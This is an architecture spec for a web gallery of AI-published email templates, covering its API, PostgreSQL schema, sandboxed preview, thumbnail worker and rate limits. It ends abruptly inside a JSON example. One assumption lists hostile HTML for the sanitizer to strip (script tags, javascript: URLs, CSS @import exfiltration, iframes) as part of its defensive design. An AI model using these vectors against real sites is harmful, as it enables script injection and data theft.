# Template Gallery — System Architecture (Phase 1)

> Owner: Architect · Project: first-test-project · Contract: [[Tasks/PHASE-1-BRIEF]]
> Companion UX spec: [[UX-Specs/00-UX-Flow]]

This document is the implementation-ready architecture for **Template Gallery**: a read-first web
app that displays email templates published by AI agents, plus a versioned publish API that lets a
new agent publish without touching the website's code.

---

## 1. Executive Summary

- A stateless **Fastify JSON API** (TypeScript, Node 20) is the single entry point for both human
  browsing and agent publishing; a **React SPA** is served as static assets behind the same CDN.
- **PostgreSQL 16** is the only stateful dependency for data: it holds templates, versions, the
  ingest audit trail, API keys, full-text search, and the thumbnail job outbox.
- Template **HTML is untrusted input**: it is sanitized on ingest and rendered only inside a fully
  sandboxed, opaque-origin `<iframe sandbox="">`; it never executes in the app origin.
- **Thumbnails and inline images live in S3-compatible object storage**, rendered asynchronously by
  a headless-Chromium worker; the app never blocks an ingest request on rendering.
- Publishing is **idempotent and race-safe** via `content_hash` (html+subject) + a per-agent
  `Idempotency-Key`, enforced in one DB transaction with row locking and unique constraints.

### Decisions

| Decision | Choice | Why | Rejected alternative |
|---|---|---|---|
| Language / framework | TypeScript 5.x, Node.js 20 LTS, Fastify 4.x | Schema-first request validation (JSON Schema via `ajv`), lowest overhead HTTP framework, one language across API + worker | Express (no built-in validation/schema, slower); NestJS (DI/boilerplate overhead for a read-first app) |
| Database | PostgreSQL 16 | `JSONB` for `variables`, `tsvector` full-text search, `SELECT … FOR UPDATE` + unique constraints for idempotency races | MySQL (weaker JSONB/FTS, no advisory locks parity); MongoDB (no transactional FK integrity for version chains) |
| Object storage | S3-compatible: MinIO (local/dev), Cloudflare R2 (prod) | Cheap, CDN-ready, zero egress (R2); brief forbids assets in DB/repo | PostgreSQL `bytea` (bloats DB, no CDN); local filesystem (doesn't scale across instances) |
| Rendering (preview) | Sanitized HTML → `<iframe sandbox="">` with `srcdoc` (opaque origin) + CSP | Untrusted HTML cannot execute scripts or touch app cookies/storage; no extra origin/DNS to run | Same-origin iframe (XSS vector); full server-side sanitize-to-trusted-markup (lossy for table/inline-style email HTML) |
| Auth (API) | Per-agent API key, `X-Api-Key` header, SHA-256-hashed at rest | High-entropy 256-bit keys; fast lookup; per-agent scoping of idempotency + audit | OAuth2 client credentials (overkill, no IdP in v1); a single shared master key (no per-agent audit/revocation) |
| Hosting | v1: single VM + docker-compose (Caddy, app, worker, Postgres, MinIO); prod: managed Postgres + R2 | Fastest path to a working system; managed services drop in later without code change | On-prem bare metal (ops burden); serverless functions (cold starts hurt headless rendering, no long-lived worker) |
| Search | PostgreSQL `tsvector` + GIN (full-text), `pg_trgm` for slug/name prefix | Zero extra service; enough for v1 scale (thousands of templates) | Elasticsearch/Meilisearch (infra + sync cost with no v1 benefit) |
| Background jobs | Separate worker process polling a Postgres **transactional outbox** table (`thumbnail_job`) | Thumbnail render is decoupled from ingest (never blocks the API); no Redis needed in v1; outbox gives at-least-once delivery | Synchronous render in the request path (timeouts, couples ingest to headless latency); BullMQ + Redis (extra infra) |
| API key hashing | SHA-256 (hex) of the full key, stored with a 8-char plaintext prefix for display | Keys are 256-bit CSPRNG tokens, so a fast hash is cryptographically sufficient and keeps auth lookups O(1) | bcrypt/argon2 (needless cost for 256-bit random tokens, slows every auth request) |
| Migrations | `node-pg-migrate`, forward-only, applied by deploy before app start | Versioned, checksummed, runs in the Node toolchain we already have | Flyway (JVM dependency); hand-rolled SQL files (no ordering/checksums) |

---

## 2. Assumptions & Constraints

1. **Single tenant in v1.** One admin account, one logical workspace; every owned row still carries
   `tenant_id` and `owner_id` so multi-user RBAC is an additive migration, not a rewrite.
   *Testable:* no row in `email_template` or `api_key` has a NULL `tenant_id`.
2. **Single admin account in v1.** Multi-user login is out of scope; the admin session model must
   not preclude adding an IdP later. *Testable:* exactly one admin credential exists in config.
3. **The generating agent owns HTML.** The gallery never edits `html`, `subject`, or `variables`;
   curation only touches metadata + `status`. *Testable:* `PATCH` schema rejects `html`/`subject`/
   `variables`/`preheader`/`plain_text` fields.
4. **A slug is a stable, globally unique, URL-safe identifier.** Agents must reuse the same slug for
   the same logical template across versions (slug stability is a producer rule, §13).
   *Testable:* `UNIQUE (slug)` constraint; slug matches `^[a-z0-9][a-z0-9-]{0,63}[a-z0-9]$`.
5. **HTML is untrusted and may be hostile.** We assume an agent can send `<script>`, `javascript:`
   URLs, `@import` CSS exfiltration, or `<iframe>` in the HTML. *Testable:* the sanitization policy
   (§8) strips all of these before any render.
6. **One idempotency key is scoped to one agent.** `Idempotency-Key` is unique per `source_agent`,
   not globally. *Testable:* `UNIQUE (source_agent, idempotency_key)` on `ingest_event`.
7. **`content_hash` is derived, never trusted.** The server recomputes the hash from the received
   payload; clients cannot submit a hash. *Testable:* the publish JSON Schema (§13) has no
   `content_hash` field and the server rejects it as an unknown field.
8. **Object storage is the only place assets live.** No thumbnail or inline image bytes in Postgres
   or the repo. *Testable:* grep of the codebase shows no `bytea` image column and no image files
   under version control.
9. **Time is UTC.** All timestamps are `timestamptz`, serialized as RFC 3339 UTC (`Z` suffix).
   *Testable:* every API timestamp ends in `Z` and every column is `timestamptz`.
10. **v1 scale is bounded.** Fewer than 10 template-producing agents, fewer than 10k templates,
    publish rate under ~1 req/s sustained. Anything above that follows the scaling path in §11.
    *Testable:* load test targets in §11 are met before we claim the 10x step.

---

## 3. System Context

### C4 Level 1 — System Context

```mermaid
flowchart LR
    OP[Alon / Operator<br/>web browser] -->|HTTPS browse, search,<br/>preview, export, curate| TG[Template Gallery]
    AG1[Copy Agent] -->|publish via API key| TG
    AG2[Design Agent] -->|publish via API key| TG
    AG3[Lifecycle Agent] -->|publish via API key| TG
    TG -->|read/write rows| PG[(PostgreSQL 16)]
    TG -->|thumbnails + images| OS[(S3-compatible<br/>object storage)]
    CDN[CDN] -->|caches static assets<br/>+ thumbnails| OS
    OP -->|loads static assets<br/>+ thumbnails| CDN
```

### C4 Container Diagram

```mermaid
flowchart LR
    subgraph Client
        B[Operator Browser]
    end
    subgraph Template Gallery [Template Gallery system]
        W[Web App<br/>React 18 SPA<br/>static assets]
        API[API<br/>Fastify 4 / Node 20<br/>REST + JSON Schema]
        WKR[Thumbnail Worker<br/>Node 20 + Playwright<br/>headless Chromium]
        DB[(PostgreSQL 16<br/>templates, versions,<br/>ingest audit, api_keys,<br/>outbox, FTS)]
        OS[(S3-compatible storage<br/>thumbnails, proxied images)]
        RPROXY[Caddy reverse proxy<br/>TLS termination]
    end
    CDN[CDN / R2<br/>static assets + thumbnails]
    AG[Template-producing agents<br/>copy / design / lifecycle]

    B -->|HTTPS| RPROXY
    AG -->|HTTPS + X-Api-Key| RPROXY
    RPROXY -->|/api/*| API
    RPROXY -->|/static/*| CDN
    API -->|SQL| DB
    API -->|write outbox job<br/>same tx as ingest| DB
    WKR -->|poll outbox| DB
    WKR -->|PUT rendered thumbnail| OS
    API -->|read thumbnail URLs| OS
    W -->|fetches data via| API
    CDN -->|origin| OS
    B -->|loads assets/thumbnails| CDN
```

Notes: The Web App is served as prebuilt static files, so the browser talks to the API for data and
the CDN for assets. The Thumbnail Worker is a separate process from the API (different scaling unit),
so headless rendering never shares a request thread with ingestion.

---

## 4. Component Breakdown

### 4.1 Web App (React SPA)

- **Responsibility.** Gallery grid, category/tag filters, search box, template detail (sandboxed
  preview, version history, raw-HTML tab, variables table), export/download, curation form.
- **Tech.** React 18 + TypeScript, Vite build, TanStack Query for server state, static export served
  by the CDN. No SSR (no public SEO requirement in v1; see Decisions).
- **Scaling unit.** Stateless static files; scales horizontally for free behind any CDN.
- **Failure mode.** Cannot render (bad deploy) → CDN keeps serving the last good build; browser
  shows an error boundary. Degrades independently of the API.

### 4.2 API (Fastify)

- **Responsibility.** The entire v1 REST surface (§6): ingest/upsert, list/search, detail, versions,
  patch, health. Auth, validation, rate limiting, idempotency, the ingest transaction (§7).
- **Tech.** Fastify 4.x + `@fastify/ajv` (or built-in `ajv`), `pg` (node-postgres) connection pool,
  `pino` logging, `prom-client` metrics. Runs as N stateless replicas.
- **Scaling unit.** One stateless process; scale horizontally behind the reverse proxy. No in-memory
  state except the Postgres connection pool and a per-process rate-limit counter (see §11 for the
  shared-counter upgrade).
- **Failure mode.** Instance crash → health check removes it from the pool; in-flight transactions
  roll back. DB down → returns 503, ingest and read endpoints fail fast (no queueing in-process).

### 4.3 Thumbnail Worker

- **Responsibility.** Poll `thumbnail_job` (the outbox), render the version's sanitized HTML in
  headless Chromium, produce a WebP thumbnail, PUT it to object storage, and write
  `thumbnail_url` back to `template_version`.
- **Tech.** Node 20 + Playwright (bundled Chromium), running as a single process with a bounded
  concurrency (default 2 renders in parallel).
- **Scaling unit.** One worker per render-concurrency tier; horizontally scalable if render demand
  grows (each worker claims jobs atomically via `FOR UPDATE SKIP LOCKED`).
- **Failure mode.** Render crash → job stays unclaimed and is retried by the next poll (lease/attempt
  counter, max 3 attempts). Chromium OOM → process supervisor restarts the worker; jobs are not
  lost because state lives in Postgres, not the worker.

### 4.4 PostgreSQL

- **Responsibility.** Source of truth for `EmailTemplate`, `TemplateVersion`, `IngestEvent`,
  `ApiKey`, the outbox, full-text search, and (via constraints) idempotency guarantees.
- **Tech.** PostgreSQL 16, extensions `pgcrypto` (UUIDs), `pg_trgm` (fuzzy slug/name). One database,
  schema `public`. Migrations via `node-pg-migrate`.
- **Scaling unit.** One primary instance in v1. Scale vertically first; add a read replica when
  read throughput dominates (§11). Connection pooling via PgBouncer once replicas exceed ~20.
- **Failure mode.** Primary down → API returns 503 on all endpoints; WAL-based point-in-time
  recovery restores from the last backup (§12).

### 4.5 Object Storage (S3-compatible)

- **Responsibility.** Thumbnails (`thumbnail_url` targets) and proxied inline images, keyed by
  content hash. No HTML stored here (HTML lives in `template_version.html`; see §5).
- **Tech.** S3 API. Dev: MinIO single node. Prod: Cloudflare R2 (S3-compatible, zero egress) with
  the CDN in front.
- **Scaling unit.** Managed; scales without code change. Bucket versioning + lifecycle rules (§9).
- **Failure mode.** Storage down → thumbnails 404 (gallery shows the placeholder), ingests still
  succeed because the outbox job retries; no data loss while Postgres holds the job + URL state.

### 4.6 CDN / Reverse Proxy

- **Responsibility.** CDN caches static assets + thumbnails (immutable, cache forever). Caddy
  terminates TLS, routes `/api/*` to the API and everything else to static/CDN.
- **Tech.** Cloudflare (or any CDN) in front of R2; Caddy 2 for the v1 single-VM edge.
- **Scaling unit.** Managed; no app concern.
- **Failure mode.** CDN cache miss on storage outage → thumbnails placeholder; app still served from
  cache.

---

## 5. Data Model

All SQL below is PostgreSQL 16 DDL. `tenant_id`/`owner_id` use a fixed sentinel UUID
`00000000-0000-0000-0000-000000000001` in v1 (single tenant); they exist so multi-tenancy is an
additive migration, per the brief.

### 5.1 DDL

```sql
CREATE EXTENSION IF NOT EXISTS pgcrypto;   -- gen_random_uuid()
CREATE EXTENSION IF NOT EXISTS pg_trgm;    -- trigram index for slug/name search

CREATE TYPE template_status AS ENUM ('draft', 'active', 'archived');

CREATE TABLE email_template (
  id                 uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  tenant_id          uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  owner_id           uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  slug               text NOT NULL,
  name               text NOT NULL,
  description        text NOT NULL DEFAULT '',
  category           text NOT NULL DEFAULT '',
  tags               text[] NOT NULL DEFAULT '{}',
  status             template_status NOT NULL DEFAULT 'draft',
  current_version_id uuid,                        -- FK added below (circular)
  source_agent       text NOT NULL,
  search_tsv         tsvector NOT NULL,           -- maintained by ingest/PATCH handlers
  created_at         timestamptz NOT NULL DEFAULT now(),
  updated_at         timestamptz NOT NULL DEFAULT now(),
  CONSTRAINT uq_email_template_slug UNIQUE (slug),
  CONSTRAINT ck_email_template_slug CHECK (slug ~ '^[a-z0-9][a-z0-9-]{0,63}[a-z0-9]$'),
  CONSTRAINT ck_email_template_name CHECK (length(trim(name)) > 0 AND length(name) <= 200)
);

CREATE TABLE template_version (
  id            uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  tenant_id     uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  template_id   uuid NOT NULL REFERENCES email_template(id) ON DELETE CASCADE,
  version       integer NOT NULL,
  subject       text NOT NULL,
  preheader     text NOT NULL DEFAULT '',
  html          text NOT NULL,
  plain_text    text,
  variables     jsonb NOT NULL DEFAULT '[]'::jsonb,
  thumbnail_url text,
  content_hash  text NOT NULL,
  created_at    timestamptz NOT NULL DEFAULT now(),
  CONSTRAINT uq_template_version_num   UNIQUE (template_id, version),
  CONSTRAINT uq_template_version_hash  UNIQUE (template_id, content_hash),
  CONSTRAINT ck_template_version_subject CHECK (length(trim(subject)) > 0 AND length(subject) <= 200),
  CONSTRAINT ck_template_version_html    CHECK (length(html) > 0 AND length(html) <= 524288),
  CONSTRAINT ck_template_version_hashfmt CHECK (content_hash ~ '^[a-f0-9]{64}$'),
  CONSTRAINT ck_template_version_varsz  CHECK (jsonb_array_length(variables) <= 50)
);

-- Resolve the circular FK: current_version_id -> template_version
ALTER TABLE email_template
  ADD CONSTRAINT fk_email_template_current_version
  FOREIGN KEY (current_version_id) REFERENCES template_version(id)
  ON DELETE SET NULL DEFERRABLE INITIALLY DEFERRED;

CREATE TABLE ingest_event (
  id              uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  tenant_id       uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  template_id     uuid NOT NULL REFERENCES email_template(id) ON DELETE CASCADE,
  version_id      uuid REFERENCES template_version(id) ON DELETE SET NULL,
  source_agent    text NOT NULL,
  idempotency_key text NOT NULL,
  received_at     timestamptz NOT NULL DEFAULT now(),
  payload_bytes   integer NOT NULL,
  outcome         text NOT NULL DEFAULT 'created_version',  -- created_version | deduplicated | replayed | error
  CONSTRAINT uq_ingest_event_idem UNIQUE (source_agent, idempotency_key),
  CONSTRAINT ck_ingest_event_outcome CHECK (outcome IN ('created_version','deduplicated','replayed','error'))
);

CREATE TABLE api_key (
  id           uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  tenant_id    uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  owner_id     uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  source_agent text NOT NULL,
  key_prefix   text NOT NULL,          -- first 8 chars after the 'tg_' prefix, for display
  key_hash     text NOT NULL,          -- hex(sha256(raw_key))
  scopes       text[] NOT NULL DEFAULT ARRAY['templates:write'],
  status       text NOT NULL DEFAULT 'active',   -- active | revoked
  created_at   timestamptz NOT NULL DEFAULT now(),
  last_used_at timestamptz,
  revoked_at   timestamptz,
  CONSTRAINT uq_api_key_hash UNIQUE (key_hash),
  CONSTRAINT ck_api_key_hashfmt CHECK (key_hash ~ '^[a-f0-9]{64}$'),
  CONSTRAINT ck_api_key_status CHECK (status IN ('active','revoked'))
);

CREATE TABLE thumbnail_job (           -- transactional outbox for async rendering
  id           uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  version_id   uuid NOT NULL REFERENCES template_version(id) ON DELETE CASCADE,
  status       text NOT NULL DEFAULT 'pending',   -- pending | running | done | failed
  attempts     integer NOT NULL DEFAULT 0,
  created_at   timestamptz NOT NULL DEFAULT now(),
  claimed_at   timestamptz,
  finished_at  timestamptz,
  CONSTRAINT ck_thumbnail_job_status CHECK (status IN ('pending','running','done','failed'))
);

CREATE TABLE audit_log (               -- admin-side audit trail (curation, key rotation)
  id         uuid PRIMARY KEY DEFAULT gen_random_uuid(),
  tenant_id  uuid NOT NULL DEFAULT '00000000-0000-0000-0000-000000000001',
  actor      text NOT NULL,            -- 'admin' or agent source_agent
  action     text NOT NULL,            -- e.g. template.status_changed, api_key.rotated
  target     text NOT NULL,            -- e.g. slug or key_prefix
  detail     jsonb NOT NULL DEFAULT '{}'::jsonb,
  created_at timestamptz NOT NULL DEFAULT now()
);
```

### 5.2 Indexes and the query each serves

```sql
-- email_template
CREATE UNIQUE INDEX uq_email_template_slug_btree ON email_template (slug);
--   serves GET /api/v1/templates/{slug} (point lookup) and the ingest upsert-by-slug.

CREATE INDEX idx_email_template_updated ON email_template (updated_at DESC, id DESC);
--   serves the default gallery list, newest first, keyset cursor (updated_at, id).

CREATE INDEX idx_email_template_status_updated ON email_template (status, updated_at DESC, id DESC);
--   serves GET /api/v1/templates?status=active|draft|archived ordered newest first.

CREATE INDEX idx_email_template_category ON email_template (category, updated_at DESC)
  WHERE category <> '';
--   serves the category-chip filter (?category=welcome) via a partial index (most rows are categorized).

CREATE INDEX idx_email_template_tags_gin ON email_template USING GIN (tags);
--   serves ?tag=signup as `tags @> ARRAY[$1]`.

CREATE INDEX idx_email_template_source_agent ON email_template (source_agent);
--   serves the "filter by producing agent" view (filter, not v1 endpoint — reserved).

CREATE INDEX idx_email_template_search_tsv ON email_template USING GIN (search_tsv);
--   serves ?q=<terms> as `search_tsv @@ plainto_tsquery('english', $1)`.
--   search_tsv is weighted: A=name, B=description, C=current version subject (see 5.4).

CREATE INDEX idx_email_template_slug_trgm ON email_template USING GIN (slug gin_trgm_ops);
--   serves prefix/typo-tolerant slug autocomplete in the admin UI (nice-to-have).

-- template_version
-- UNIQUE (template_id, version) already indexes version-history pagination:
--   serves GET /api/v1/templates/{slug}/versions ORDER BY version DESC.
-- UNIQUE (template_id, content_hash) indexes idempotency replay:
--   serves the "same content already published?" probe in the ingest transaction.

-- ingest_event
-- UNIQUE (source_agent, idempotency_key) indexes the replay probe:
--   serves the "has this key been seen?" lookup in the ingest transaction.
CREATE INDEX idx_ingest_event_template ON ingest_event (template_id, received_at DESC);
--   serves the per-template audit trail read.

-- api_key
-- UNIQUE (key_hash) indexes auth: `SELECT ... WHERE key_hash = $1`.
CREATE INDEX idx_api_key_source_agent ON api_key (source_agent);
--   serves "list/rotate keys for one agent" in admin.

-- thumbnail_job
CREATE INDEX idx_thumbnail_job_claim ON thumbnail_job (status, created_at)
  WHERE status = 'pending';
--   serves the worker's claim query: SELECT ... WHERE status='pending' ORDER BY created_at
--   FOR UPDATE SKIP LOCKED LIMIT $N.

-- audit_log
CREATE INDEX idx_audit_log_target ON audit_log (target, created_at DESC);
--   serves "who touched this template/key, in order".
```

### 5.3 `variables` JSONB shape

`variables` is a JSON array of declared merge variables. Every element validates against this
shape; the server enforces it on ingest (no DB constraint needed beyond the array-length cap).

```json
[
  { "name": "firstName", "required": true,  "example": "Ada"     },
  { "name": "trialDays", "required": false, "example": 14        },
  { "name": "unused",    "required": false                        }
]
```

Rules (enforced in the publish schema, §13):

- `name`: string matching `^[A-Za-z_][A-Za-z0-9_]*$`, max 64 chars, unique within the array.
- `required`: boolean, defaults to `false` when omitted.
- `example`: optional; any JSON scalar (string/number/boolean/null); omitted means "no example".
- Max 50 entries; duplicate `name` is a 400 `invalid_request`.

### 5.4 `search_tsv` maintenance

`search_tsv` is **application-maintained**, not trigger-maintained, to keep the DDL free of a
cross-table trigger. It is computed and written in the two places that mutate searchable fields:

```
search_tsv = setweight(to_tsvector('english', name),        'A')
          || setweight(to_tsvector('english', description), 'B')
          || setweight(to_tsvector('english', subject),     'C')
```

- On **ingest** (§7): written inside the same transaction as the version insert, using the incoming
  `name`, `description`, and `subject`.
- On **PATCH** (§6): rewritten when `name` or `description` change; `subject` weight is left intact
  (subject changes only via a new version).

Rejected alternative: a DB trigger on `template_version`/`email_template` (correct but hides search
state behind triggers that are hard to reason about across the ingest + patch paths).

### 5.5 Migration strategy

- Tool: `node-pg-migrate`. Migrations live in `db/migrations/`, named
  `NNNN_description.{ts,sql}` in ascending order, and are committed to the repo.
- **Forward-only in production**: no `down` migrations are ever run against prod; a bad migration is
  corrected by a new forward migration.
- Each migration runs in a single transaction by default (DDL in Postgres is transactional); the
  one exception is `CREATE INDEX CONCURRENTLY`, which is applied in a separate non-transactional
  migration with a `-- no-tx` marker.
- Deploy order: run `node-pg-migrate up` **before** the new app build starts serving (the deploy
  script does migrations → health check → cut over). The API is version-pinned so old and new
  instances coexist during a rolling deploy; additive migrations keep both working.
- The initial migration is a single `0001_init.sql` containing all DDL in §5.1–5.2.

---

## 6. API Contract

### 6.1 Endpoint table

| Method | Path | Auth | Purpose | Success |
|---|---|---|---|---|
| POST | `/api/v1/templates` | `X-Api-Key` (agent) | Ingest / upsert-publish a template or version | `201` created, `200` replayed/deduped |
| GET | `/api/v1/templates` | none | List with `q`, `category`, `tag`, `status`, `source_agent`, `sort`, `page`, `size` | `200` |
| GET | `/api/v1/templates/{slug}` | none | Detail incl. current version + full HTML | `200` |
| GET | `/api/v1/templates/{slug}/versions` | none | Version history (metadata only) | `200` |
| GET | `/api/v1/templates/{slug}/versions/{version}` | none | One specific version incl. full HTML | `200` |
| PATCH | `/api/v1/templates/{slug}` | admin session | Metadata/status only (no HTML) | `200` |
| GET | `/api/v1/preview/image?u=<url>` | none | Proxied fetch of a remote image (SSRF-guarded, content-addressed cache; §8.3) | `200` image bytes; guarded failures return the §6.2 error envelope (`400`/`403`/`502`/`504`/`413`/`415`) |
| GET | `/api/v1/health` | none | Readiness: DB + object storage ping | `200` / `503` |
| GET | `/api/v1/health/live` | none | Liveness: process up, no dependency checks | `200` |

Auth is specified per endpoint. Publish (`POST`) is API-key auth; curation (`PATCH`) is the admin
session (cookie). All reads are public in v1 (single-tenant; the operator is the only human).

List query parameters for `GET /api/v1/templates` (filter semantics in §6.7, paging in §6.4):

- `source_agent`: exact match on `source_agent`; repeatable, values **OR**-combined (a template has
  exactly one `source_agent`, so AND semantics would always be empty). Served by the existing
  `idx_email_template_source_agent` index (§5.2).
- `sort`: `updated_at` (default) | `created_at` | `name`. `updated_at` and `created_at` order
  **descending** (newest first); `name` orders **ascending** (A–Z). Default `updated_at desc`.

### 6.2 Error envelope

Every non-2xx response uses one shape, with a stable `code` (string) and a request id for log
correlation:

```json
{
  "error": {
    "code": "template_not_found",
    "message": "No template with slug 'winback-7'.",
    "request_id": "req_01HZV6P8K4M2T0FJ",
    "details": {}
  }
}
```

`details` is an object with machine-readable extras (e.g. `{"field": "variables", "reason": "duplicate name"}`)
and is omitted when empty. `request_id` matches the `X-Request-Id` response header and the `request_id`
field of the structured log line.

### 6.3 Error codes and HTTP mapping

| Code | HTTP | Meaning |
|---|---|---|
| `invalid_request` | 400 | Body failed JSON Schema validation, or a field is malformed (slug, variables); or the proxy `u` param is missing/malformed or a disallowed scheme (§8.3) |
| `missing_idempotency_key` | 400 | `Idempotency-Key` header absent or not a UUID on `POST` |
| `unauthenticated` | 401 | Missing or unknown API key (or missing admin session for `PATCH`) |
| `invalid_api_key` | 401 | Key is present but revoked |
| `forbidden` | 403 | Key lacks the required scope, or the image proxy refused a private/reserved address (§8.3) |
| `not_found` | 404 | Slug or version does not exist |
| `method_not_allowed` | 405 | Wrong HTTP method for a known path |
| `conflict` | 409 | Slug race: two agents create the same slug with different first content in the same window |
| `payload_too_large` | 413 | Body or field exceeds a size cap (§9), or the proxied image exceeds 5 MB (§8.3) |
| `unsupported_media_type` | 415 | `Content-Type` is not `application/json` on `POST`/`PATCH`, or the proxy response is not `image/*` (§8.3) |
| `rate_limited` | 429 | Rate limit exceeded (see 6.7) |
| `internal` | 500 | Unhandled server error (message is generic; details go to logs) |
| `bad_gateway` | 502 | Upstream image fetch failed: hostname did not resolve, more than one redirect, or the fetch otherwise failed (§8.3) |
| `service_unavailable` | 503 | DB or object storage dependency down (health + read/write) |
| `gateway_timeout` | 504 | Upstream image fetch exceeded the 3 s connect / 5 s total budget (§8.3) |

### 6.4 Pagination semantics (list endpoints)

`GET /api/v1/templates` uses **page + size** (offset) pagination by default, because the gallery
renders a total count ("N templates"), numbered pages, and shareable `?page=3` URLs — none of which
keyset cursors can express. `GET /api/v1/templates/{slug}/versions` keeps **keyset (cursor)
pagination**: its history is bounded per template and the UI loads it as "older versions", which is a
natural cursor.

#### Page-based pagination (`/templates`)

- `page`: integer, 1-based, default `1`. Out-of-range values are **clamped, not rejected**: `page`
  below 1 is treated as 1; `page` past the last page returns the last page. The response echoes the
  applied page in `page.number`, so a client detects clamping when that value differs from the
  request (matching the UX "clamp to the last page" rule).
- `size`: integer, default `24`, max `100` (above 100 clamped to 100, below 1 clamped to 1). This is
  the page size; the sibling UX spec calls it `limit` — the canonical API name is `size`.
- Ordering is controlled by `sort` (§6.1); a stable tiebreaker `id DESC` is always appended, so a row
  that ties on the sort key cannot appear on two pages or be skipped.

Response envelope:

```json
{
  "data": [ "..." ],
  "page": {
    "number": 1,
    "size": 24,
    "total": 247,
    "has_more": true
  }
}
```

- `number` echoes the applied (clamped) page; `size` echoes the applied page size; `total` is the
  number of rows matching the filters *before* paging; `has_more` is `number * size < total`.
- `total` is **exact** in v1: a `COUNT(*)` over the filtered result set, run in the same query batch
  as the page fetch. At the §2.10 scale bound (< 10k templates) an exact count is cheap. If a future
  scale point makes it expensive, `total` degrades to an *estimated* value via an additive
  `estimated_total` field — never a breaking change.

#### Keyset pagination (upgrade path + `/versions`)

The prior cursor design is retained as the documented **upgrade path** for `/templates`. OFFSET
costs O(offset) because Postgres must scan and discard every preceding row, so deep pages degrade
linearly. At the §2.10 v1 scale bound of **10,000 templates**, switch `/templates` to keyset
pagination over `(updated_at DESC, id DESC)` — the existing `idx_email_template_updated` index — and
return the legacy `pagination.next_cursor` envelope. Below 10,000 rows OFFSET is acceptable: the
scan-and-discard cost is at most a few thousand rows, comfortably within the read SLO, and it buys
stable page numbers and shareable URLs that cursors cannot.

`GET /api/v1/templates/{slug}/versions` keeps keyset pagination ordered `(version DESC)`, unchanged
(see §6.7): a cursor is an opaque, base64url-encoded JSON object carrying the last row's sort keys;
clients must treat it as opaque and pass it back verbatim. `next_cursor` is `null` when there are no
more rows (the query fetches one extra row and reports `has_more` accordingly).

### 6.5 Rate-limit headers

Rate limiting applies to API-key-authenticated endpoints (the publish path). Per key: **60 requests
per minute** (rolling window). The response carries:

```
X-RateLimit-Limit: 60
X-RateLimit-Remaining: 59
X-RateLimit-Reset: 1733212800        # unix epoch seconds when the window resets
```

On exhaustion the server returns `429` with `code: "rate_limited"` and the same headers. In v1 the
counter is in-memory per API instance (single instance); the shared-counter upgrade is §11 step 2.

### 6.6 API versioning policy

- Versioning is **in the URL path** (`/api/v1/...`). Breaking changes (removed fields, changed
  semantics, changed response shape) require a new major: `/api/v2/...`.
- Additive changes (new endpoints, new optional response fields) ship within `v1` without a bump.
- When `v2` ships, `v1` is deprecated (a `Deprecation: true` response header) and kept for **12
  months**, with a `Sunset` header naming the shutdown date. Producers are notified via the
  changelog and the integration contract (§13).

### 6.7 Request/response examples

**POST `/api/v1/templates`** — publish (201, new version created)

Request:

```
POST /api/v1/templates HTTP/1.1
Host: gallery.example.com
Content-Type: application/json
X-Api-Key: $TG_API_KEY
Idempotency-Key: 8f14e45f-ceea-4a2e-8b1c-3a1f5e9d2b77
```

```json
{
  "slug": "welcome-email",
  "name": "Welcome Email",
  "description": "Sent immediately after signup.",
  "category": "welcome",
  "tags": ["onboarding", "signup"],
  "subject": "Welcome to {{product}}!",
  "preheader": "Your account is ready",
  "html": "<!doctype html><html><body><h1>Welcome, {{firstName}}</h1></body></html>",
  "plain_text": "Welcome, {{firstName}}!",
  "variables": [
    { "name": "product",   "required": true,  "example": "Acme" },
    { "name": "firstName", "required": false, "example": "Ada"  }
  ]
}
```

Response (201 Created):

```json
{
  "template_id": "5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44",
  "slug": "welcome-email",
  "version": 1,
  "url": "https://gallery.example.com/templates/welcome-email",
  "thumbnail_url": null,
  "status": "draft",
  "replayed": false,
  "content_hash": "9c0d7f1e2a4b5c6d7e8f9a0b1c2d3e4f5a6b7c8d9e0f1a2b3c4d5e6f7a8b9c0d"
}
```

`thumbnail_url` is `null` until the async worker finishes rendering (see §9); the client can poll
`GET /api/v1/templates/{slug}` for it.

**GET `/api/v1/templates`** — list with search/filter/sort/pagination

Request: `GET /api/v1/templates?q=welcome&category=onboarding&tag=signup&status=active&source_agent=copy-agent&sort=updated_at&page=1&size=24`

Response (200):

```json
{
  "data": [
    {
      "id": "5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44",
      "slug": "welcome-email",
      "name": "Welcome Email",
      "description": "Sent immediately after signup.",
      "category": "welcome",
      "tags": ["onboarding", "signup"],
      "status": "active",
      "source_agent": "copy-agent",
      "current_version": {
        "version": 3,
        "subject": "Welcome to {{product}}!",
        "thumbnail_url": "https://cdn.example.com/templates/5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44/versions/3/thumbnail.webp"
      },
      "updated_at": "2026-12-03T09:14:22Z"
    }
  ],
  "page": {
    "number": 1,
    "size": 24,
    "total": 247,
    "has_more": true
  }
}
```

Filter semantics: `q` runs full-text search over name/description/subject (§5.4). `category` is an
exact match. `tag` matches any of the row's tags (repeatable `?tag=a&tag=b` = AND across tags).
`status` is an exact match. `source_agent` is an exact match, repeatable and OR-combined.
`sort` selects the ordering (`updated_at` default, `created_at`, or `name`; §6.1). Unknown query
parameters are ignored.

**GET `/api/v1/templates/{slug}`** — detail incl. current version

Request: `GET /api/v1/templates/welcome-email`

Response (200):

```json
{
  "id": "5b0f0e6f-4c2a-4a1f-9d3c-7a2b8e1f6c44",
  "slug": "welcome-email",
  "name": "Welcome Email",
  "description": "Sent immediately after signup.",
  "category": "welcome",
  "tags": ["onboarding", "signup"],
  "status": "active",
  "source_agent": "copy-agent",
  "created_at": "2026-11-01T10:00:00Z",
  "updated_at": "2026-12-03T09:14:22Z",
  "current_version": {
    "id": "7d1a9b2c-3e4f-5a6b-7c8d-9e0f1a2b3c4d",
    "version": 3,
    "subject": "Welcome to {{product}}!",
    "preheader": "Your account is ready",
